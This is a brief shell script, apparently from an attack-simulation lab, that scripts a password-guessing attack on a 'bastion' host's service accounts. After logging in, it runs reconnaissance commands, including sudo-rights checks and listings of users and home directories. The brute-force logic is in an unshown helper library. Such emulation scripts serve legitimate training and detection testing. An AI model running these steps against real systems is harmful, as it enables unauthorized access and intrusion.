#!/bin/sh
# Guess passwords on the bastion, get in with the one that works, then settle in (T1110 -> T1078).
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
step "Guessing passwords for service accounts on the bastion"
guess bastion deploy jenkins ansible
step "Narrowing in on the 'deploy' account"
guess bastion deploy
step "Logging in with the password that finally works"
break_in bastion "id"
step "Checking what this account can do (sudo rights, groups)"
break_in bastion "id; groups; sudo -n -l"
step "Looking around from the foothold"
break_in bastion "hostname; uname -a; who; ls -la /home"
say "foothold established on bastion as $CREDS_USER"
done_attack "break-in finished"
